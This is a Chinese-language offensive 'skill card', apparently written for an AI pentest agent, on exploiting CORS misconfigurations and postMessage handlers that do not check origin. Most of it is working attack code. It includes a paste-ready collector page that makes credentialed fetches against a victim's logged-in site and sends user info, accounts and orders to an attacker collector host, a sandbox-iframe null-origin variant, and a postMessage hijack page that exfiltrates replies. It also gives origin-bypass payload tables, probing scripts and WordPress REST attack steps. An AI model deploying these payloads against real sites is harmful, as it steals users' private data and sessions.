---
name: cors-postmessage
aliases: ["页面发消息不验来源", "iframe嵌进去能读东西吗", "aca回显还带credentials", "前端监听消息不查来源"]
description: >-
  跨域信任配置错误工序卡。触发：`Access-Control-Allow-Origin` 回显了你发过去的 Origin；
  `Access-Control-Allow-Credentials: true` 和通配/回显同时出现；`ACAO: null`；
  SPA + REST（`/api/user/info`、`/api/auth/me`）；前端 JS 里有 `postMessage(`、`addEventListener('message'`；
  页面嵌 iframe（支付、客服、SSO）而消息不带 `event.origin` 校验。
  产出：能否在浏览器里跨源读到身份数据（不只是 curl 看到头），或 postMessage 能否被任意源驱动。
group: http
chain_stage: ② 互联网资产权限·跨域信任
absorbed:
  - cors-exploitation
  - cors-misconfiguration
  - cors-cross-origin-misconfiguration
  - hunt-cors
  - cors-chain-automation
version: 1.0.0
---

# CORS 与 postMessage 跨域信任

## 一、触发信号

- 响应头：`Access-Control-Allow-Origin` 等于我发的 `Origin`（回显），或 `null`，或 `*`。
- 同时出现 `Access-Control-Allow-Credentials: true`（回显 + credentials = 最高危组合）。
- 前端用自定义头 `access_token` / `Authorization`，而不是 Cookie（此时 `ACAO: *` + `ACAC: true` 也有利用面，浏览器只挡 Cookie）。
- 敏感接口路径：`/api/user/info`、`/api/account`、`/api/auth/me`、`/api/me`、`/v1/user`、`/api/settings`、`/api/orders`。
- `Vary: Origin` 缺失（回显型 CORS 会顺手把缓存毒化）。
- 前端 bundle 里：`postMessage(`、`window.parent.postMessage`、`addEventListener('message'`，且 handler 里只读 `e.data` 不判 `e.origin`。
- 页面被别的域嵌 iframe（支付回调、客服、单点登录 iframe）。

## 二、判据（四档）

| 级别 | 门槛 | 记什么 |
|---|---|---|
| `cors-confirmed` | CORS 面：① `Origin: https://<COLLAB>` → `ACAO: https://<COLLAB>` 且 `ACAC: true`；② 响应含**身份私有数据**（用户名/手机号/订单/余额/角色，至少 1 条他人或敏感字段）；③ **真实浏览器**在 `<COLLAB>` 页面跑 `fetch(credentials:'include')` 实测拿到该 JSON（贴 DevTools/抓包）。postMessage 面：从 `<COLLAB>` 页面 `postMessage` 过去，被驱动方回传 token/数据或执行了动作，且不需要 `event.origin` 在白名单 | 回显头原文、私有字段样例（脱敏）、浏览器实测响应、`Vary` 是否缺失 |
| `cors-unverified` | `ACAO` 回显但 `ACAC: false`；或 `ACAO: *` + 接口用 Bearer 自定义头（脚本无法自动带 token）。需要配合 XSS/token 泄露才有用 | 头原文 + 「缺哪一环」 |
| `cors-hint` | `ACAO: *` 且响应非敏感；只在 `OPTIONS` 上异常；`null` 只出现在 4xx/错误响应；`postMessage` 存在但 handler 有 origin 校验（校验弱但没证明可绕） | 命中的头与位置 |
| `false-positive` | `ACAO: *` + 无 `ACAC` + 公开数据（`/api/config`、`/api/version`、行情）；`Vary: Origin` 且只回显白名单内域；我发的 `Origin` 恰好本身在白名单（同域测试）；`ACAO` 由 nginx `add_header` 统一加但被 `Cross-Origin-Resource-Policy: same-origin` / CSP 挡住；`postMessage` 只影响我自己的 iframe | 排除原因（写明是哪一条） |

**硬门槛**：只有 curl 看到 `ACAO` 回显一律 `unverified`。`confirmed` 必须落到**浏览器实测**或**拿到私有数据**。

## 三、命令

### 3.1 头探测矩阵（Origin 变体一次跑完）

```bash
export T=<TARGET>; export P=/api/user/info; export C=https://<COLLAB>
for o in "$C" "null" "https://evil.$T" "https://$T.$C" "http://$T" "https://$T" "https://$T:443" "https://${T}:8443" "https://sub.$T"; do
  printf '%-32s ' "$o"
  curl -sS -o /dev/null -D- -H "Origin: $o" -H "Cookie: <COOKIE>" "https://$T$P" | grep -iE 'access-control-allow-(origin|credentials|headers|methods|expose)' | tr -d '\r' | tr '\n' ' '; echo
  sleep 1; done
```

读法：`ACAO` 值 == 我发的 `o` → 回显；`ACAC: true` → 带票可读，直接进 §3.3。

### 3.2 预检与实际请求必须分开看

```bash
export T=<TARGET>; export C=https://<COLLAB>
curl -sS -o /dev/null -D- -X OPTIONS "https://$T/api/account" -H "Origin: $C" -H "Access-Control-Request-Method: POST" -H "Access-Control-Request-Headers: content-type,authorization" | grep -iE 'access-control|vary' | tr -d '\r'
curl -sS -o /tmp/real.b -D- -X POST "https://$T/api/account" -H "Origin: $C" -H "Content-Type: application/json" -H "Cookie: <COOKIE>" --data '{"probe":1}' | grep -iE 'access-control' | tr -d '\r'
```

预检有 `ACAO`、实际请求没有 → 浏览器拒，不能利用（记 `unverified`）。反过来才是洞。

### 3.3 浏览器实测 collector（判据核心，整页可粘贴）

`<COLLAB>` 上托管这一页，受害者（已登录目标站）访问即触发：

```html
<!doctype html><meta charset="utf-8"><script>
const OUT='https://<COLLAB>/c', TGT='https://<TARGET>';
async function grab(path){ try{
  const r=await fetch(TGT+path,{credentials:'include'}); const t=await r.text();
  await fetch(OUT,{method:'POST',mode:'no-cors',body:JSON.stringify({path,status:r.status,len:t.length,body:t.slice(0,100000)})});
 }catch(e){ await fetch(OUT,{method:'POST',mode:'no-cors',body:JSON.stringify({path,err:String(e)})}); } }
['/api/user/info','/api/account','/api/auth/me','/api/orders?size=100'].forEach(grab);
// null origin 变体：sandbox iframe（Origin: null）
const f=document.createElement('iframe'); f.sandbox='allow-scripts';
f.srcdoc=`<script>fetch('${TGT}/api/user/info',{credentials:'include'}).then(r=>r.text()).then(t=>parent.postMessage(t,'*')).catch(e=>parent.postMessage('ERR '+e,'*'));<\/script>`;
window.addEventListener('message',e=>fetch(OUT,{method:'POST',mode:'no-cors',body:'NULL:'+e.data}));
document.body.appendChild(f);
</script>
```

collector 端（起在 `<VPS>` 的 443，脚本见 `xss-to-admin` §3.3）：`curl -sS "https://<COLLAB>/selftest" -d 'hello' && tail -1 /opt/hook/hits.log`。

### 3.4 postMessage 收消息端探测（找「谁在听」）

```js
// 在目标页面上执行（DevTools / browser-automation / kimi-webbridge 均可）
(function () {
  window.__m = []; window.addEventListener('message', e => window.__m.push({origin: e.origin, data: e.data}), true);
  [{type:'getToken'},{action:'getUserInfo'},{cmd:'export',pageSize:5000},
   {type:'navigate',url:'https://<COLLAB>/pm'},{type:'setLang',lang:'x'}].forEach(p => window.postMessage(JSON.stringify(p),'*'));
  setTimeout(() => console.log(JSON.stringify(window.__m)), 3000);
})();
```

命中判据：回传里有 token/用户 JSON，或页面真的跳到了 `<COLLAB>`。**只从 `<COLLAB>` 页面发，才算跨源可驱动**。

### 3.5 跨源发消息（从攻击者页面真正打一发）

```html
<iframe id="v" src="https://<TARGET>/chat" style="width:1px;height:1px;border:0"></iframe>
<script>
const w = document.getElementById('v').contentWindow;
setTimeout(() => { w.postMessage(JSON.stringify({action:'history',after:0}),'*'); w.postMessage('{"type":"auth","token":"x"}','*'); }, 2500);
window.addEventListener('message', e => fetch('https://<COLLAB>/c', {method:'POST', mode:'no-cors', body: e.origin + '|' + JSON.stringify(e.data)}));
</script>
```

### 3.6 回显 + 缺 `Vary: Origin` → 顺手缓存毒化

```bash
export T=<TARGET>; export C=https://<COLLAB>
curl -sS -o /dev/null -H "Origin: $C" "https://$T/api/user/info?cx=$(openssl rand -hex 3)"
curl -sS -D- -o /dev/null "https://$T/api/user/info" | grep -iE 'access-control-allow-origin|vary|x-cache|age'
```

无 `Vary: Origin` 且 `ACAO` 被缓存 → 交 `cache-poisoning`，本卡只记录该头未进键。

### 3.7 批量端点扫描（把 CORS 面摸全）

```python
# cors_scan.py <base> <origin>  —— 依赖 httpx
import sys, httpx
base, origin = sys.argv[1].rstrip('/'), sys.argv[2]
EPS = ['/api/user/info','/api/user/profile','/api/account','/api/auth/me','/api/me',
       '/v1/user','/v2/user','/api/settings','/api/config','/api/orders','/api/wallet']
with httpx.Client(timeout=8, follow_redirects=True) as c:
    for ep in EPS:
        for hdrs in ({'Origin': origin}, {'Origin': 'null'}, {'Origin': origin, 'Content-Type': 'application/json'}):
            try: r = c.post(base+ep, headers=hdrs, json={'probe':1}) if 'Content-Type' in hdrs else c.get(base+ep, headers=hdrs)
            except Exception as e: print(ep, 'ERR', e); continue
            acao = r.headers.get('access-control-allow-origin', '-'); acac = r.headers.get('access-control-allow-credentials', '-')
            if acao != '-' and (origin in acao or acao in ('null', '*')):
                print('%-24s %-6s ACAO=%-28s ACAC=%-5s len=%d' % (ep, r.request.method, acao, acac, len(r.content)))
```

### 补充：hunt-cors 的可执行细节

**白名单正则的四类缺陷（按这张表挑 payload，比乱试快一个数量级）**

| 服务端正则形态 | 缺陷 | 能通过的攻击 Origin |
|---|---|---|
| `^https?://.*\.target\.com$` | 无缺陷（点已转义 + 有尾锚） | 简单绕过不成立，转子域接管 |
| `^https?://.*target\.com`（点未转义） | `.` 匹配任意字符 | `https://eviltarget.com`、`https://targetXcom.evil.com` |
| `^https://.*\.target\.com`（缺尾锚 `$`） | 只校验开头 | `https://x.target.com.evil.com` |
| `startsWith("https://target")` / `contains("target.com")` | 前缀/子串匹配 | `https://target.evil.com`、`https://evil.com/?target.com` |

```bash
for ORIGIN in "https://evil.target.com" "https://eviltarget.com" "https://x.target.com.evil.com" \
  "https://target.com.evil.com" "https://target.com%60.evil.com" "http://target.com"; do
  printf '%-38s ' "$ORIGIN"
  curl -sS -o /dev/null -D- "https://<TARGET>/api/me" -H "Origin: $ORIGIN" -H "Cookie: <COOKIE>" \
    | grep -iE 'access-control-allow-(origin|credentials)' | tr -d '\r' | tr '\n' ' '; echo
done
```

- `%60`（反引号）、`\x60` 这类**浏览器会发出的特殊 Origin** 值得单独试：部分解析器把反引号/下划线当字母处理。
- 只有服务端把我**可注册的** Origin 回显进 `ACAO` 且 `ACAC: true`，才算绕过成功；回显 `null` 另算（配 sandbox iframe）。

**WordPress REST 默认就是反射型 CORS（实测常见，值得先打一发）**

```bash
curl -sI "https://<TARGET>/wp-json/wp/v2/users" -H "Origin: https://evil.com" | grep -i access-control
# 期望危险回显：access-control-allow-origin: https://evil.com + access-control-allow-credentials: true
```

浏览器侧一次拿全用户/文章/媒体（`/wp-json/wp/v2/users`、`/posts?per_page=100`、`/media?per_page=100`，全部 `credentials:"include"`）；WP Engine 与自建 Apache/nginx 的默认 REST 配置都有这个形态，不是某家主机特有。

**预检才是写权限的门（GET 过了不代表能写）**

```bash
curl -sS -o /dev/null -D- -X OPTIONS "https://<TARGET>/api/account/email" -H "Origin: https://evil.com" \
  -H "Access-Control-Request-Method: PUT" -H "Access-Control-Request-Headers: x-custom-auth, content-type" \
  | grep -i access-control
```

回显 `ACAO: https://evil.com` + `ACAC: true` + `Allow-Methods` 含 `PUT/DELETE` + `Allow-Headers` 含自定义鉴权头 ⇒ 任意源可发**带认证的写请求**，转 `csrf`。

**postMessage 弱校验的三种写法与对应绕过值**（`grep -rEn "addEventListener\(['\"]message" *.js | grep -v '\.origin'` 先找漏网的）

| 代码 | 绕过值 |
|---|---|
| `.indexOf("target.com") > -1` | `https://target.com.evil.com` |
| `.endsWith("target.com")` | `https://eviltarget.com` |
| `.startsWith("https://target")` | `https://target.evil.com` |
| 完全不校验 | 任意源 |

**扫描器只做 triage，不作为证据**：`corsy -u https://<TARGET> -t 10 --headers "Cookie: <COOKIE>"`、`nuclei -u https://<TARGET> -t http/misconfiguration/cors/`、`httpx -H "Origin: https://evil.com" -match-string "access-control-allow-origin"`。命中后一律回浏览器实测（本卡 §3.3）。

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 回显 + credentials + 私有数据 | 会话数据外带定级 | `session-token-lifecycle`、`api-data-exfil` |
| `Origin: null` 可读（配合 sandbox iframe） | 找可嵌页面放大 | `xss-to-admin` |
| 子域被信任 + 子域接管 | 借子域发起跨源请求 | `asset-takeover` |
| postMessage 可驱动动作 | 改密/加管理员 → 接管 | `account-takeover-chain` |
| `ACAO` 缺 `Vary` | 缓存毒化 | `cache-poisoning` |
| 只有 `ACAO: *`（无票） | 不升级，记 hint | `evidence-gate` |

## 五、常见假阴性（这几条最容易判成"没有 CORS 问题"）

1. **只发 `-I`（HEAD）**：不少框架 HEAD 不带 `ACAO`，GET/POST 才有。用 GET 和 POST 各来一发。
2. **只测预检**：`OPTIONS` 有 `ACAO`、实际请求没有 → 浏览器照样拒。判据必须看实际请求的响应。
3. **`ACAO: *` + `ACAC: true` 就判"浏览器会拒所以无洞"**：如果是 Bearer/自定义头而不是 Cookie，任意源仍能读（一旦拿到 token）。两种凭证要分开判。
4. **用 `http://` 的 collector 测 `https://` 目标**：白名单只允许 https，测试自然失败；collector 必须有可信证书。
5. **Cookie 带 `SameSite=Lax/Strict`**：跨站 `fetch` 不带 Cookie，看着像"不可利用"——那是 Cookie 策略问题，不是 CORS 问题，改用 `Origin: null` + iframe 或找同站 XSS。
6. **curl 能过、浏览器不过**：应用按 `Sec-Fetch-Site: cross-site` 或 `Sec-Fetch-Mode` 拒。判据必须落到真实浏览器。
7. **对自家 Origin 测试**：我发的 `Origin` 恰好是白名单成员，`ACAO` 回显就以为能投毒；换成 `<COLLAB>` 再跑。

## 六、清理与留痕

- collector 上收到的他人数据只留脱敏摘要（字段名 + 长度 + sha256），原文当场删；报告里贴脱敏样例。
- 测试页面（§3.3 / §3.5）测完下线，`/var/www/html` 不留文件。
- 若通过 postMessage 触发过真实动作（改设置、加好友），按原值改回并记录。
- `Vary` 缺失导致的缓存污染走 `cache-poisoning` §3.7 purge，并把窗口写进报告。
- 报告字段：端点 / 回显的 Origin / `ACAC` / 私有字段清单 / 浏览器实测证据 / `Vary` 状态。
- 结论必须区分「curl 看到头」与「浏览器读到数据」——这是本卡最容易含混的地方。

## 七、与相邻卡的分工

- `csrf`：CORS 是"能不能读"，CSRF 是"能不能改"。本卡不判 CSRF；反之 CSRF 卡不重复测 CORS。
- `xss-to-admin`：CORS 只是数据出口，后台会话劫持归那张。
- `cache-poisoning`：`Vary: Origin` 缺失造成的缓存污染归缓存卡。
- `asset-takeover`：子域信任需要先接管子域，接管动作归那张。
- `jwt-abuse`：接口用 Bearer 时，票能不能伪造归 JWT 卡，本卡只证跨源可读。
